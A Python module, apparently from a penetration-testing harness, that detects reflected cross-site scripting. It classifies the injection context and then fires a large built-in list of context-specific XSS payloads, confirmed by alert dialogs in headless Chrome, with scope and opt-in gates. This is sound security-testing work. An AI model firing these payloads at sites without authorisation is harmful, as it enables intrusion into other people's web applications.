#!/usr/bin/env python3
"""xss_context.py - context-aware reflected XSS with browser confirmation.

The injection point matters more than the payload list:

  html text      -> <svg onload=...>
  attribute      -> "> / '> breakout, or inline handler
  comment        -> --> breakout
  tag block      -> </title>, </style>, </textarea>, ...
  script block   -> </script> breakout
  JS string      -> ';alert(1)// / ";alert(1)// / ${alert(1)}
  URL attribute  -> javascript: / data:
  XML            -> x:script namespace vector

The module first injects a benign marker, classifies where it lands, then tries
the payloads for that context. A finding is `confirmed` only when headless
Chrome observes the dialog (or an OOB callback). Otherwise it is a `candidate`
with the context and reflection evidence.

Config (--xss-context xss.json):

{
  "confirm": true,
  "allow_payload": true,
  "allow_state_change": false,
  "browser": true,
  "max_payloads": 10,
  "endpoints": [
    {"method": "GET", "path": "/search", "param": "q", "transport": "query"},
    {"method": "POST", "path": "/search", "param": "q", "transport": "form"}
  ]
}
"""
import json
import os
import re
import secrets
from typing import List
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

import requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

import scope as scope_mod

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()
SCRIPT_TAGS = ("script",)
TAG_BLOCKS = ("title", "style", "textarea", "noscript", "iframe")
URL_ATTRS = {"href", "src", "action", "formaction", "data"}

GENERIC = [
    '"><svg onload=alert(1)>',
    "'><svg onload=alert(1)>",
    '</script><svg onload=alert(1)>',
]

PAYLOADS = {
    "html_text": [
        '<svg onload=alert(1)>',
        '<svg/onload=alert(1)>',
        '<img src=x onerror=alert(1)>',
        '<script>alert(1)</script>',
        '<details open ontoggle=alert(1)>',
        '<k onmouseover=alert(1)>x</k>',
    ],
    "attr_double": [
        '"><svg onload=alert(1)>',
        '" autofocus onfocus="alert(1)',
        '" onmouseover="alert(1)',
        '"><img src=x onerror=alert(1)>',
    ],
    "attr_single": [
        "'><svg onload=alert(1)>",
        "' autofocus onfocus='alert(1)",
        "' onmouseover='alert(1)",
        "'><img src=x onerror=alert(1)>",
    ],
    "attr_unquoted": [
        ' onmouseover=alert(1) autofocus',
        ' onfocus=alert(1) autofocus',
        '><svg onload=alert(1)>',
    ],
    "comment": [
        '--><svg onload=alert(1)>',
        '--><script>alert(1)</script>',
        '--><img src=x onerror=alert(1)>',
    ],
    "tag_block": [
        '</title><svg onload=alert(1)>',
        '</style><svg onload=alert(1)>',
        '</textarea><svg onload=alert(1)>',
        '</noscript><svg onload=alert(1)>',
        '</iframe><svg onload=alert(1)>',
    ],
    "script_block": [
        '</script><svg onload=alert(1)>',
        '</script><script>alert(1)</script>',
        '</script><script src=data:,alert(1)>',
    ],
    "js_single": [
        "';alert(1);//",
        "'-alert(1)-'",
        "\\';alert(1);//",
        "'}alert(1);{'",
    ],
    "js_double": [
        '";alert(1);//',
        '"-alert(1)-"',
        '\\";alert(1);//',
        '"}alert(1);{"',
    ],
    "js_template": [
        "${alert(1)}",
        "`-alert(1)-`",
    ],
    "url_attr": [
        "javascript:alert(1)",
        "data:,alert(1)",
        "javascript:alert(1)//",
    ],
    "xml": [
        '<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>',
        '<_:script xmlns:_="http://www.w3.org/1999/xhtml" src="data:,alert(1)"/>',
    ],
    "markdown": [
        "[click](javascript:alert(1))",
        "[click]:javascript:alert(1)",
        "<javascript:alert(1)>",
    ],
    "ssi": [
        '<<!--#set var="x" value="svg onload=alert(1)"--><!--#echo var="x"-->>',
    ],
    "json": [
        '"--><svg onload=alert(1)><!--',
        '"1=\'><svg onload=alert(1)>',
    ],
}

# Modern handlers, mutation-XSS chains, and framework expression probes.
PAYLOADS["html_text"] += [
    '<input autofocus onfocus=alert(1)>',
    '<video><source onerror=alert(1)>',
    '<audio><source onerror=alert(1)>',
    '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">',
]
PAYLOADS["attr_double"] += [
    '" onpointerover="alert(1)',
    '" onbeforetoggle="alert(1)',
]
PAYLOADS["attr_single"] += [
    "' onpointerover='alert(1)",
    "' onbeforetoggle='alert(1)",
]
PAYLOADS["js_template"] += [
    "{{constructor.constructor('alert(1)')()}}",
    "{{$eval.constructor('alert(1)')()}}",
    "${constructor.constructor('alert(1)')()}",
]
PAYLOADS["url_attr"] += [
    "java\tscript:alert(1)",
    "java\nscript:alert(1)",
    "&#x6a;avascript:alert(1)",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
]
PAYLOADS["xml"] += [
    '<svg xmlns="http://www.w3.org/2000/svg"><animate onbegin="alert(1)" attributeName="x" dur="1s"/></svg>',
]


def finding(severity, title, url, detail="", evidence="", request=None,
            response=None, confidence="candidate"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "xss_context", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:500],
         "confidence": confidence}
    if request:
        f["request"] = request
    if response:
        f["response"] = response
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _with_param(url, name, value):
    parsed = urlparse(url)
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    query[name] = value
    return urlunparse(parsed._replace(query=urlencode(query)))


def _send(session, endpoint, base, param, value, transport):
    method = str(endpoint.get("method") or "GET").upper()
    path = str(endpoint.get("path") or "/")
    url = path if path.startswith(("http://", "https://")) else urljoin(base, path)
    headers = dict(endpoint.get("headers") or {})
    if method == "GET":
        return session.get(_with_param(url, param, value), headers=headers,
                           timeout=15, verify=False), url, method
    if transport == "json":
        return session.request(method, url, json={param: value},
                               headers=headers, timeout=15, verify=False), url, method
    return session.request(method, url, data={param: value},
                           headers=headers, timeout=15, verify=False), url, method


def classify(text, marker):
    """Return {context, tag, quote, executable, detail} for a marker."""
    idx = text.find(marker)
    if idx < 0:
        return None
    prefix = text[:idx]
    rest = text[idx + len(marker):]
    low = prefix.lower()

    if low.rfind("<!--") > low.rfind("-->"):
        return {"context": "comment", "tag": "", "quote": "",
                "executable": "-->" in rest,
                "detail": "inside an HTML comment"}

    script_open = low.rfind("<script")
    script_close = low.rfind("</script")
    in_script = script_open > script_close

    last_lt = prefix.rfind("<")
    last_gt = prefix.rfind(">")
    in_tag = last_lt > last_gt

    if in_script and not in_tag:
        segment = text[script_open:idx]
        body = segment[segment.rfind(">") + 1:] if ">" in segment else segment
        for quote, name in (("`", "js_template"), ("'", "js_single"),
                            ('"', "js_double")):
            if body.count(quote) % 2 == 1:
                return {"context": name, "tag": "script", "quote": quote,
                        "executable": True,
                        "detail": f"inside a script string ({name})"}
        return {
            "context": "script_block", "tag": "script", "quote": "",
            "executable": True, "detail": "inside a script block"}

    if in_tag:
        segment = text[last_lt:idx]
        tag_m = re.match(r"<\s*([a-zA-Z0-9:-]+)", segment)
        tag = tag_m.group(1).lower() if tag_m else ""
        eq = segment.rfind("=")
        if eq != -1:
            after = segment[eq + 1:].lstrip()
            if after and after[0] in "\"'":
                quote = after[0]
                if quote not in after[1:]:
                    name_m = re.findall(r"([\w:-]+)\s*=\s*$", segment[:eq + 1])
                    name = name_m[-1].lower() if name_m else ""
                    if name in URL_ATTRS:
                        return {"context": "url_attr", "tag": tag, "quote": quote,
                                "executable": True,
                                "detail": f"inside {name}= attribute"}
                    return {
                        "context": "attr_double" if quote == '"' else "attr_single",
                        "tag": tag, "quote": quote, "executable": True,
                        "detail": f"inside a quoted {tag or 'tag'} attribute"}
        return {"context": "attr_unquoted", "tag": tag, "quote": "",
                "executable": True,
                "detail": f"inside an unquoted {tag or 'tag'} attribute"}

    for tag in TAG_BLOCKS:
        if low.rfind("<" + tag) > low.rfind("</" + tag):
            return {"context": "tag_block", "tag": tag, "quote": "",
                    "executable": True,
                    "detail": f"inside <{tag}> text block"}

    if text.lstrip().startswith("<?xml"):
        return {"context": "xml", "tag": "", "quote": "",
                "executable": True, "detail": "inside an XML document"}

    return {"context": "html_text", "tag": "", "quote": "",
            "executable": True, "detail": "in HTML text"}


def payloads_for(ctx, limit=6):
    out = list(PAYLOADS.get(ctx.get("context"), []))
    if ctx.get("context") == "tag_block" and ctx.get("tag"):
        out.insert(0, f"</{ctx['tag']}><svg onload=alert(1)>")
    for payload in GENERIC:
        if payload not in out:
            out.append(payload)
    return out[:max(1, limit)]


def _browser_confirm(base, endpoint, param, payload, transport, targets):
    """Load the injected request in Chrome; return True on a dialog."""
    if os.environ.get("HARNESS_NO_BROWSER") == "1":
        return None
    try:
        from playwright.sync_api import sync_playwright
    except Exception:  # noqa: BLE001
        return None

    scope = scope_mod.current_scope() if hasattr(scope_mod, "current_scope") else None
    hosts = {(urlparse(t).hostname or "").lower() for t in targets}
    seen = []

    def allowed(candidate):
        host = (urlparse(candidate).hostname or "").lower()
        if scope is not None:
            try:
                return scope.permits_url(candidate)
            except Exception:  # noqa: BLE001
                return False
        return host in hosts

    launch = {"headless": True,
              "args": ["--no-sandbox", "--disable-dev-shm-usage"]}
    chrome = os.environ.get("CHROME_PATH") or "/usr/bin/google-chrome"
    if os.path.exists(chrome):
        launch["executable_path"] = chrome

    with sync_playwright() as p:
        browser = p.chromium.launch(**launch)
        context = browser.new_context(ignore_https_errors=True)
        page = context.new_page()
        page.route("**/*", lambda route: (
            route.continue_() if route.request.url.startswith(("data:", "about:"))
            or allowed(route.request.url) else route.abort()))

        def on_dialog(dialog):
            seen.append(dialog.message or "dialog")
            dialog.dismiss()

        page.on("dialog", on_dialog)
        try:
            method = str(endpoint.get("method") or "GET").upper()
            path = str(endpoint.get("path") or "/")
            base_url = (path if path.startswith(("http://", "https://"))
                        else urljoin(base, path))
            if method == "GET":
                page.goto(_with_param(base_url, param, payload),
                          wait_until="load", timeout=15000)
            elif transport == "json":
                return False
            else:
                page.goto("about:blank")
                page.evaluate(
                    """([action, name, value]) => {
                        const f = document.createElement('form');
                        f.method = 'POST'; f.action = action;
                        const i = document.createElement('input');
                        i.name = name; i.value = value;
                        f.appendChild(i); document.body.appendChild(f);
                        f.submit();
                    }""", [base_url, param, payload])
                page.wait_for_timeout(1500)
            page.wait_for_timeout(900)
        except Exception:  # noqa: BLE001
            pass
        finally:
            context.close()
            browser.close()
    return bool(seen)


def run(targets: List[str], xss_context: str = None, auth_token: str = None,
        oob=None):
    if not xss_context:
        print("[SKIP] xss_context: no --xss-context config", flush=True)
        return []
    try:
        cfg = json.load(open(xss_context))
    except Exception as exc:  # noqa: BLE001
        print(f"[ERROR] xss_context: cannot read config: {exc}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_payload") is not True:
        print("[REFUSE] xss_context: confirm and allow_payload must be true",
              flush=True)
        return []
    endpoints = cfg.get("endpoints") or []
    if not endpoints:
        print("[REFUSE] xss_context: endpoints list is required", flush=True)
        return []
    browser = cfg.get("browser") is not False
    limit = int(cfg.get("max_payloads", 10))

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue

        for endpoint in endpoints:
            method = str(endpoint.get("method") or "GET").upper()
            if method not in ("GET", "HEAD", "POST", "PUT", "PATCH"):
                continue
            if method not in ("GET", "HEAD") and cfg.get("allow_state_change") is not True:
                print(f"[skip] xss_context: {method} needs allow_state_change",
                      flush=True)
                continue
            param = str(endpoint.get("param") or "q")
            transport = str(endpoint.get("transport") or "query").lower()
            marker = "xss" + secrets.token_hex(4)
            resp, url, _ = _send(session, endpoint, base, param, marker, transport)
            if not resp or not resp.text or marker not in resp.text:
                print(f"[skip] xss_context: {method} {param}: no reflection",
                      flush=True)
                continue
            ctype = (resp.headers.get("Content-Type") or "").lower()
            if ctype and not any(t in ctype for t in (
                    "text/html", "application/xhtml", "text/xml",
                    "application/xml", "application/javascript",
                    "text/javascript")):
                print(f"[skip] xss_context: {method} {param}: response is "
                      f"{ctype.split(';')[0]}, not an HTML/XML/JS document",
                      flush=True)
                continue
            forced = endpoint.get("context")
            if forced:
                ctx = {"context": forced, "tag": "", "quote": "",
                       "executable": True,
                       "detail": f"forced {forced} context"}
            else:
                ctx = classify(resp.text, marker)
            if not ctx:
                print(f"[skip] xss_context: {method} {param}: context unknown",
                      flush=True)
                continue
            print(f"[*] xss_context: {method} {param}: {ctx['detail']}", flush=True)
            if not ctx.get("executable"):
                print("[skip] xss_context: reflection is not executable without "
                      "a breakout", flush=True)
                continue

            candidate = None
            confirmed = None
            for payload in payloads_for(ctx, limit):
                payload_resp, _, _ = _send(session, endpoint, base, param,
                                           payload, transport)
                if not payload_resp or payload not in (payload_resp.text or ""):
                    continue
                if candidate is None:
                    candidate = (payload, payload_resp)
                if browser and method in ("GET", "HEAD"):
                    hit = _browser_confirm(base, endpoint, param, payload,
                                           transport, targets)
                    if hit:
                        confirmed = (payload, payload_resp)
                        break
                if not browser:
                    break

            if confirmed:
                payload, payload_resp = confirmed
                finding(
                    "HIGH",
                    f"Reflected XSS (browser-confirmed): {param}",
                    url,
                    f"{ctx['detail']}; payload executed in headless Chrome",
                    payload_resp.text[:400],
                    request={"method": method, "url": url},
                    response={"status": payload_resp.status_code,
                              "excerpt": (payload_resp.text or "")[:300]},
                    confidence="confirmed")
            elif candidate:
                payload, payload_resp = candidate
                finding(
                    "MEDIUM",
                    f"Reflected XSS candidate ({ctx['context']}): {param}",
                    url,
                    f"{ctx['detail']}; unescaped reflection, browser not "
                    f"confirmed",
                    payload_resp.text[:400],
                    request={"method": method, "url": url},
                    response={"status": payload_resp.status_code,
                              "excerpt": (payload_resp.text or "")[:300]},
                    confidence="candidate")

    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
